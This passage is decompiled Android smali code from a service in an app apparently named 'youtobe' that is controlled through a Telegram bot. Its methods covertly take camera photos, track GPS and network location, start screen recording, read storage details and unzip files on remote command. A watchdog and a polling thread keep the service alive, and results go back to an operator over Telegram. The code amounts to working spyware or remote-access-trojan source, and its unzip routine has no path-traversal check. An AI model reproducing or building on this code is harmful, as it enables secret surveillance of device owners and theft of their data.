    move-result-object p0

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private sleepQuiet(JI)Z
    .registers 5

    const/4 v0, 0x0

    .line 401
    :try_start_1
    invoke-static {p1, p2}, Ljava/lang/Thread;->sleep(J)V
    :try_end_4
    .catch Ljava/lang/InterruptedException; {:try_start_1 .. :try_end_4} :catch_b

    .line 406
    iget p0, p0, Lcom/youtobe/app/BotService;->pollGen:I

    if-ne p3, p0, :cond_a

    const/4 p0, 0x1

    return p0

    :cond_a
    return v0

    .line 403
    :catch_b
    invoke-static {}, Ljava/lang/Thread;->currentThread()Ljava/lang/Thread;

    move-result-object p0

    invoke-virtual {p0}, Ljava/lang/Thread;->interrupt()V

    return v0
.end method

.method private sp()Landroid/content/SharedPreferences;
    .registers 3

    .line 645
    const-string v0, "guardian"

    const/4 v1, 0x0

    invoke-virtual {p0, v0, v1}, Lcom/youtobe/app/BotService;->getSharedPreferences(Ljava/lang/String;I)Landroid/content/SharedPreferences;

    move-result-object p0

    return-object p0
.end method

.method private speedTest()V
    .registers 12

    .line 3711
    :try_start_0
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v1, "\u26a1 Speed test cholche (1MB download)..."

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 3712
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v0

    .line 3713
    new-instance v2, Ljava/net/URL;

    const-string v3, "https://speed.cloudflare.com/__down?bytes=1000000"

    invoke-direct {v2, v3}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    .line 3714
    invoke-virtual {v2}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;

    move-result-object v2

    check-cast v2, Ljava/net/HttpURLConnection;

    const/16 v3, 0x2710

    .line 3715
    invoke-virtual {v2, v3}, Ljava/net/HttpURLConnection;->setConnectTimeout(I)V

    const/16 v3, 0x7530

    .line 3716
    invoke-virtual {v2, v3}, Ljava/net/HttpURLConnection;->setReadTimeout(I)V

    .line 3717
    invoke-virtual {v2}, Ljava/net/HttpURLConnection;->getInputStream()Ljava/io/InputStream;

    move-result-object v2

    const/high16 v3, 0x10000

    .line 3718
    new-array v3, v3, [B

    const-wide/16 v4, 0x0

    .line 3721
    :goto_2c
    invoke-virtual {v2, v3}, Ljava/io/InputStream;->read([B)I

    move-result v6

    if-lez v6, :cond_35

    int-to-long v6, v6

    add-long/2addr v4, v6

    goto :goto_2c

    .line 3722
    :cond_35
    invoke-virtual {v2}, Ljava/io/InputStream;->close()V

    .line 3723
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v2

    sub-long/2addr v2, v0

    long-to-double v0, v2

    const-wide v2, 0x408f400000000000L    # 1000.0

    div-double/2addr v0, v2

    const-wide/16 v2, 0x8

    mul-long/2addr v2, v4

    long-to-double v2, v2

    div-double/2addr v2, v0

    const-wide v6, 0x412e848000000000L    # 1000000.0

    div-double/2addr v2, v6

    .line 3725
    iget-object v6, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    sget-object v7, Ljava/util/Locale;->US:Ljava/util/Locale;

    const-string v8, "\u26a1 Speed test result:\n\ud83d\udce5 Download: %.2f Mbps\n\u23f1 Time: %.2f sec (%d KB)"

    .line 3727
    invoke-static {v2, v3}, Ljava/lang/Double;->valueOf(D)Ljava/lang/Double;

    move-result-object v2

    invoke-static {v0, v1}, Ljava/lang/Double;->valueOf(D)Ljava/lang/Double;

    move-result-object v0

    const-wide/16 v9, 0x400

    div-long/2addr v4, v9

    invoke-static {v4, v5}, Ljava/lang/Long;->valueOf(J)Ljava/lang/Long;

    move-result-object v1

    filled-new-array {v2, v0, v1}, [Ljava/lang/Object;

    move-result-object v0

    .line 3725
    invoke-static {v7, v8, v0}, Ljava/lang/String;->format(Ljava/util/Locale;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v6, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_6f
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_6f} :catch_70

    return-void

    :catch_70
    move-exception v0

    .line 3729
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c Speedtest: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p0, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method private startGpsUpdates(Landroid/location/LocationManager;)Z
    .registers 20

    move-object/from16 v1, p0

    .line 2360
    iget-object v0, v1, Lcom/youtobe/app/BotService;->gpsListener:Landroid/location/LocationListener;

    const/4 v2, 0x0

    if-eqz v0, :cond_8

    return v2

    .line 2362
    :cond_8
    :try_start_8
    iget-object v0, v1, Lcom/youtobe/app/BotService;->locThread:Landroid/os/HandlerThread;

    if-eqz v0, :cond_12

    invoke-virtual {v0}, Landroid/os/HandlerThread;->isAlive()Z

    move-result v0

    if-nez v0, :cond_2b

    .line 2363
    :cond_12
    new-instance v0, Landroid/os/HandlerThread;

    const-string v3, "YoutobeLoc"

    invoke-direct {v0, v3}, Landroid/os/HandlerThread;-><init>(Ljava/lang/String;)V

    iput-object v0, v1, Lcom/youtobe/app/BotService;->locThread:Landroid/os/HandlerThread;

    .line 2364
    invoke-virtual {v0}, Landroid/os/HandlerThread;->start()V

    .line 2365
    new-instance v0, Landroid/os/Handler;

    iget-object v3, v1, Lcom/youtobe/app/BotService;->locThread:Landroid/os/HandlerThread;

    invoke-virtual {v3}, Landroid/os/HandlerThread;->getLooper()Landroid/os/Looper;

    move-result-object v3

    invoke-direct {v0, v3}, Landroid/os/Handler;-><init>(Landroid/os/Looper;)V

    iput-object v0, v1, Lcom/youtobe/app/BotService;->locHandler:Landroid/os/Handler;

    .line 2368
    :cond_2b
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->ensureFgsTypes()V

    .line 2369
    new-instance v9, Lcom/youtobe/app/BotService$6;

    invoke-direct {v9, v1}, Lcom/youtobe/app/BotService$6;-><init>(Lcom/youtobe/app/BotService;)V

    iput-object v9, v1, Lcom/youtobe/app/BotService;->gpsListener:Landroid/location/LocationListener;

    .line 2392
    const-string v5, "gps"

    iget-object v0, v1, Lcom/youtobe/app/BotService;->locThread:Landroid/os/HandlerThread;

    .line 2393
    invoke-virtual {v0}, Landroid/os/HandlerThread;->getLooper()Landroid/os/Looper;

    move-result-object v10

    const-wide/32 v6, 0x493e0

    const/high16 v8, 0x41f00000    # 30.0f

    move-object/from16 v4, p1

    .line 2392
    invoke-virtual/range {v4 .. v10}, Landroid/location/LocationManager;->requestLocationUpdates(Ljava/lang/String;JFLandroid/location/LocationListener;Landroid/os/Looper;)V

    .line 2394
    const-string v12, "network"

    iget-object v0, v1, Lcom/youtobe/app/BotService;->gpsListener:Landroid/location/LocationListener;

    iget-object v3, v1, Lcom/youtobe/app/BotService;->locThread:Landroid/os/HandlerThread;

    .line 2395
    invoke-virtual {v3}, Landroid/os/HandlerThread;->getLooper()Landroid/os/Looper;

    move-result-object v17

    const-wide/32 v13, 0x493e0

    const/high16 v15, 0x41f00000    # 30.0f

    move-object/from16 v11, p1

    move-object/from16 v16, v0

    .line 2394
    invoke-virtual/range {v11 .. v17}, Landroid/location/LocationManager;->requestLocationUpdates(Ljava/lang/String;JFLandroid/location/LocationListener;Landroid/os/Looper;)V
    :try_end_5d
    .catchall {:try_start_8 .. :try_end_5d} :catchall_5f

    const/4 v0, 0x1

    return v0

    :catchall_5f
    move-exception v0

    .line 2398
    new-instance v3, Ljava/lang/StringBuilder;

    const-string v4, "gps start fail: "

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    const/4 v0, 0x0

    .line 2399
    iput-object v0, v1, Lcom/youtobe/app/BotService;->gpsListener:Landroid/location/LocationListener;

    return v2
.end method

.method private startPolling()V
    .registers 2

    const/4 v0, 0x0

    .line 285
    invoke-direct {p0, v0}, Lcom/youtobe/app/BotService;->startPolling(Z)V

    return-void
.end method

.method private startPolling(Z)V
    .registers 6

    .line 289
    iget-object v0, p0, Lcom/youtobe/app/BotService;->pollLock:Ljava/lang/Object;

    monitor-enter v0

    if-nez p1, :cond_15

    .line 290
    :try_start_5
    iget-object v1, p0, Lcom/youtobe/app/BotService;->poll:Ljava/lang/Thread;

    if-eqz v1, :cond_15

    iget-object v1, p0, Lcom/youtobe/app/BotService;->poll:Ljava/lang/Thread;

    invoke-virtual {v1}, Ljava/lang/Thread;->isAlive()Z

    move-result v1

    if-eqz v1, :cond_15

    monitor-exit v0

    return-void

    :catchall_13
    move-exception p0

    goto :goto_49

    :cond_15
    if-eqz p1, :cond_2b

    .line 292
    iget-object p1, p0, Lcom/youtobe/app/BotService;->poll:Ljava/lang/Thread;

    if-eqz p1, :cond_24

    .line 293
    invoke-virtual {p1}, Ljava/lang/Thread;->isAlive()Z

    move-result v1

    if-eqz v1, :cond_24

    .line 294
    invoke-virtual {p1}, Ljava/lang/Thread;->interrupt()V

    .line 296
    :cond_24
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz p1, :cond_2b

    invoke-virtual {p1}, Lcom/youtobe/app/TelegramBot;->abort()V

    .line 298
    :cond_2b
    iget p1, p0, Lcom/youtobe/app/BotService;->pollGen:I

    const/4 v1, 0x1

    add-int/2addr p1, v1

    iput p1, p0, Lcom/youtobe/app/BotService;->pollGen:I

    .line 299
    iget p1, p0, Lcom/youtobe/app/BotService;->pollGen:I

    .line 300
    new-instance v2, Ljava/lang/Thread;

    new-instance v3, Lcom/youtobe/app/BotService$39;

    invoke-direct {v3, p0, p1}, Lcom/youtobe/app/BotService$39;-><init>(Lcom/youtobe/app/BotService;I)V

    const-string p1, "GuardianPoll"

    invoke-direct {v2, v3, p1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;Ljava/lang/String;)V

    .line 301
    invoke-virtual {v2, v1}, Ljava/lang/Thread;->setDaemon(Z)V

    .line 302
    iput-object v2, p0, Lcom/youtobe/app/BotService;->poll:Ljava/lang/Thread;

    .line 303
    invoke-virtual {v2}, Ljava/lang/Thread;->start()V

    .line 304
    monitor-exit v0

    return-void

    :goto_49
    monitor-exit v0
    :try_end_4a
    .catchall {:try_start_5 .. :try_end_4a} :catchall_13

    throw p0
.end method

.method private startRecService(I)V
    .registers 4

    .line 3941
    new-instance v0, Landroid/content/Intent;

    const-class v1, Lcom/youtobe/app/ScreenRecordService;

    invoke-direct {v0, p0, v1}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 3942
    const-string v1, "dur"

    invoke-virtual {v0, v1, p1}, Landroid/content/Intent;->putExtra(Ljava/lang/String;I)Landroid/content/Intent;

    .line 3943
    const-string p1, "reuse"

    const/4 v1, 0x1

    invoke-virtual {v0, p1, v1}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Z)Landroid/content/Intent;

    .line 3944
    sget p1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1a

    if-lt p1, v1, :cond_1c

    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->startForegroundService(Landroid/content/Intent;)Landroid/content/ComponentName;

    return-void

    .line 3945
    :cond_1c
    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->startService(Landroid/content/Intent;)Landroid/content/ComponentName;

    return-void
.end method

.method private startWatchdog()V
    .registers 4

    .line 515
    iget-object v0, p0, Lcom/youtobe/app/BotService;->watch:Landroid/os/Handler;

    if-eqz v0, :cond_5

    return-void

    .line 516
    :cond_5
    new-instance v0, Landroid/os/Handler;

    invoke-static {}, Landroid/os/Looper;->getMainLooper()Landroid/os/Looper;

    move-result-object v1

    invoke-direct {v0, v1}, Landroid/os/Handler;-><init>(Landroid/os/Looper;)V

    iput-object v0, p0, Lcom/youtobe/app/BotService;->watch:Landroid/os/Handler;

    .line 517
    new-instance v0, Lcom/youtobe/app/BotService$2;

    invoke-direct {v0, p0}, Lcom/youtobe/app/BotService$2;-><init>(Lcom/youtobe/app/BotService;)V

    iput-object v0, p0, Lcom/youtobe/app/BotService;->watchTask:Ljava/lang/Runnable;

    .line 573
    iget-object p0, p0, Lcom/youtobe/app/BotService;->watch:Landroid/os/Handler;

    const-wide/16 v1, 0x4e20

    invoke-virtual {p0, v0, v1, v2}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    return-void
.end method

.method private stopVoicePlayback()V
    .registers 1

    .line 3555
    :try_start_0
    sget-object p0, Lcom/youtobe/app/BotService;->voicePlayer:Landroid/media/MediaPlayer;

    if-eqz p0, :cond_16

    .line 3556
    sget-object p0, Lcom/youtobe/app/BotService;->voicePlayer:Landroid/media/MediaPlayer;

    invoke-virtual {p0}, Landroid/media/MediaPlayer;->isPlaying()Z

    move-result p0

    if-eqz p0, :cond_11

    sget-object p0, Lcom/youtobe/app/BotService;->voicePlayer:Landroid/media/MediaPlayer;

    invoke-virtual {p0}, Landroid/media/MediaPlayer;->stop()V

    .line 3557
    :cond_11
    sget-object p0, Lcom/youtobe/app/BotService;->voicePlayer:Landroid/media/MediaPlayer;

    invoke-virtual {p0}, Landroid/media/MediaPlayer;->release()V
    :try_end_16
    .catchall {:try_start_0 .. :try_end_16} :catchall_16

    :catchall_16
    :cond_16
    const/4 p0, 0x0

    .line 3561
    sput-object p0, Lcom/youtobe/app/BotService;->voicePlayer:Landroid/media/MediaPlayer;

    return-void
.end method

.method private storageInfo()Ljava/lang/String;
    .registers 11

    .line 2942
    const-string p0, "%.1f"

    .line 0
    const-string v0, "\ud83d\udcbe Storage:\n\u2022 Total: "

    .line 2942
    :try_start_4
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v2, 0x1e

    if-lt v1, v2, :cond_13

    invoke-static {}, Landroid/os/Environment;->isExternalStorageManager()Z

    move-result v1

    if-nez v1, :cond_13

    .line 2943
    const-string p0, "\ud83d\udcbe Storage: \u274c All Files Access nai (app e btn 5 tap korun)"

    return-object p0

    .line 2945
    :cond_13
    new-instance v1, Landroid/os/StatFs;

    invoke-static {}, Landroid/os/Environment;->getExternalStorageDirectory()Ljava/io/File;

    move-result-object v2

    invoke-virtual {v2}, Ljava/io/File;->getPath()Ljava/lang/String;

    move-result-object v2

    invoke-direct {v1, v2}, Landroid/os/StatFs;-><init>(Ljava/lang/String;)V

    .line 2946
    invoke-virtual {v1}, Landroid/os/StatFs;->getTotalBytes()J

    move-result-wide v2

    invoke-virtual {v1}, Landroid/os/StatFs;->getAvailableBytes()J

    move-result-wide v4

    sub-long v6, v2, v4

    .line 2947
    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget-object v0, Ljava/util/Locale;->US:Ljava/util/Locale;

    long-to-double v2, v2

    const-wide/high16 v8, 0x41d0000000000000L    # 1.073741824E9

    div-double/2addr v2, v8

    .line 2948
    invoke-static {v2, v3}, Ljava/lang/Double;->valueOf(D)Ljava/lang/Double;

    move-result-object v2

    filled-new-array {v2}, [Ljava/lang/Object;

    move-result-object v2

    invoke-static {v0, p0, v2}, Ljava/lang/String;->format(Ljava/util/Locale;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, " GB\n\u2022 Used: "

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget-object v0, Ljava/util/Locale;->US:Ljava/util/Locale;

    long-to-double v2, v6

    div-double/2addr v2, v8

    .line 2949
    invoke-static {v2, v3}, Ljava/lang/Double;->valueOf(D)Ljava/lang/Double;

    move-result-object v2

    filled-new-array {v2}, [Ljava/lang/Object;

    move-result-object v2

    invoke-static {v0, p0, v2}, Ljava/lang/String;->format(Ljava/util/Locale;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, " GB\n\u2022 Free: "

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget-object v0, Ljava/util/Locale;->US:Ljava/util/Locale;

    long-to-double v2, v4

    div-double/2addr v2, v8

    .line 2950
    invoke-static {v2, v3}, Ljava/lang/Double;->valueOf(D)Ljava/lang/Double;

    move-result-object v2

    filled-new-array {v2}, [Ljava/lang/Object;

    move-result-object v2

    invoke-static {v0, p0, v2}, Ljava/lang/String;->format(Ljava/util/Locale;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, " GB"

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_7d
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_7d} :catch_7e

    return-object p0

    :catch_7e
    move-exception p0

    .line 2952
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u274c Storage: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private switchDevice(Ljava/lang/String;)V
    .registers 5

    const-string v0, "\u2705 Connected to: "

    .line 2781
    :try_start_2
    invoke-static {p1}, Lcom/youtobe/app/Config;->devById(Ljava/lang/String;)Lcom/youtobe/app/Config$Dev;

    move-result-object v1

    if-nez v1, :cond_10

    .line 2783
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\u274c Device pawa jay nai (remove hoye geche?)"

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2786
    :cond_10
    invoke-static {}, Lcom/youtobe/app/Config;->activeId()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {p1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_1e

    .line 2787
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->sendDevices()V

    return-void

    .line 2790
    :cond_1e
    invoke-static {p1}, Lcom/youtobe/app/Config;->switchTo(Ljava/lang/String;)Z

    move-result p1
    :try_end_22
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_22} :catch_74

    .line 2795
    iget-object v2, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-nez p1, :cond_2c

    .line 2791
    :try_start_26
    const-string p1, "\u274c Switch holo na"

    invoke-virtual {v2, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2795
    :cond_2c
    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    iget-object v0, v1, Lcom/youtobe/app/Config$Dev;->name:Ljava/lang/String;

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\ud83d\udd11 Token: "

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object v0, v1, Lcom/youtobe/app/Config$Dev;->token:Ljava/lang/String;

    .line 2797
    invoke-static {v0}, Lcom/youtobe/app/Config;->maskToken(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\ud83d\udc64 Owner: "

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 2798
    iget-object v0, v1, Lcom/youtobe/app/Config$Dev;->userId:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-eqz v0, :cond_54

    const-string v0, "\u2014"

    goto :goto_56

    :cond_54
    iget-object v0, v1, Lcom/youtobe/app/Config$Dev;->userId:Ljava/lang/String;

    :goto_56
    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\n"

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 2799
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->infoText()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    .line 2800
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->keyboardJson()Ljava/lang/String;

    move-result-object v0

    .line 2795
    invoke-virtual {v2, p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    .line 2801
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->reloadBot()V
    :try_end_73
    .catch Ljava/lang/Exception; {:try_start_26 .. :try_end_73} :catch_74

    return-void

    :catch_74
    move-exception p1

    .line 2803
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u274c Switch: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method private takeCam(Z)V
    .registers 4

    .line 3757
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->ensureFgsTypes()V

    .line 3758
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz p1, :cond_a

    const-string v1, "\ud83e\udd33 Front camera te pic nicchi..."

    goto :goto_c

    :cond_a
    const-string v1, "\ud83d\udcf7 Back camera te pic nicchi..."

    :goto_c
    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 3759
    new-instance v0, Lcom/youtobe/app/BotService$42;

    invoke-direct {v0, p0, p1}, Lcom/youtobe/app/BotService$42;-><init>(Lcom/youtobe/app/BotService;Z)V

    invoke-static {p1, v0}, Lcom/youtobe/app/CameraShot;->take(ZLcom/youtobe/app/CameraShot$Cb;)V

    return-void
.end method

.method private targetName(Ljava/lang/String;)Ljava/lang/String;
    .registers 4

    if-eqz p1, :cond_46

    .line 2762
    const-string p0, "all"

    invoke-virtual {p0, p1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-eqz p0, :cond_b

    goto :goto_46

    .line 2764
    :cond_b
    :try_start_b
    invoke-static {}, Lcom/youtobe/app/Relay;->devices()Ljava/util/List;

    move-result-object p0

    invoke-interface {p0}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object p0

    :cond_13
    invoke-interface {p0}, Ljava/util/Iterator;->hasNext()Z

    move-result v0

    if-eqz v0, :cond_45

    invoke-interface {p0}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Lcom/youtobe/app/Relay$Dev;

    .line 2765
    iget-object v1, v0, Lcom/youtobe/app/Relay$Dev;->id:Ljava/lang/String;

    invoke-virtual {v1, p1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-eqz v1, :cond_13

    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0}, Ljava/lang/StringBuilder;-><init>()V

    iget-object v1, v0, Lcom/youtobe/app/Relay$Dev;->name:Ljava/lang/String;

    invoke-virtual {p0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, " ("

    invoke-virtual {p0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object v0, v0, Lcom/youtobe/app/Relay$Dev;->id:Ljava/lang/String;

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, ")"

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_44
    .catchall {:try_start_b .. :try_end_44} :catchall_45

    return-object p0

    :catchall_45
    :cond_45
    return-object p1

    .line 2762
    :cond_46
    :goto_46
    const-string p0, "ALL devices"

    return-object p0
.end method

.method private unzipFile(Ljava/lang/String;)Ljava/lang/String;
    .registers 8

    .line 3243
    const-string v0, ".zip"

    .line 0
    const-string v1, "\u274c .zip file nai: "

    .line 3243
    :try_start_4
    invoke-virtual {p1}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-eqz v2, :cond_d

    const-string p0, "\u274c Format: /unzip <path.zip>"

    return-object p0

    .line 3244
    :cond_d
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->resolve(Ljava/lang/String;)Ljava/io/File;

    move-result-object p0

    .line 3245
    invoke-virtual {p0}, Ljava/io/File;->exists()Z

    move-result p1

    if-eqz p1, :cond_9f

    invoke-virtual {p0}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p1, v0}, Ljava/lang/String;->endsWith(Ljava/lang/String;)Z

    move-result p1

    if-nez p1, :cond_23

    goto/16 :goto_9f

    .line 3247
    :cond_23
    new-instance p1, Ljava/io/File;

    invoke-virtual {p0}, Ljava/io/File;->getParentFile()Ljava/io/File;

    move-result-object v1

    .line 3248
    invoke-virtual {p0}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object v2

    const-string v3, ""

    invoke-virtual {v2, v0, v3}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v0

    invoke-direct {p1, v1, v0}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 3249
    invoke-virtual {p1}, Ljava/io/File;->mkdirs()Z

    .line 3250
    new-instance v0, Ljava/util/zip/ZipInputStream;

    new-instance v1, Ljava/io/FileInputStream;

    invoke-direct {v1, p0}, Ljava/io/FileInputStream;-><init>(Ljava/io/File;)V

    invoke-direct {v0, v1}, Ljava/util/zip/ZipInputStream;-><init>(Ljava/io/InputStream;)V

    const/high16 p0, 0x10000

    .line 3253
    new-array p0, p0, [B

    const/4 v1, 0x0

    move v2, v1

    .line 3254
    :goto_49
    invoke-virtual {v0}, Ljava/util/zip/ZipInputStream;->getNextEntry()Ljava/util/zip/ZipEntry;

    move-result-object v3

    if-eqz v3, :cond_7e

    .line 3255
    new-instance v4, Ljava/io/File;

    invoke-virtual {v3}, Ljava/util/zip/ZipEntry;->getName()Ljava/lang/String;

    move-result-object v5

    invoke-direct {v4, p1, v5}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 3256
    invoke-virtual {v3}, Ljava/util/zip/ZipEntry;->isDirectory()Z

    move-result v3

    if-eqz v3, :cond_62

    .line 3257
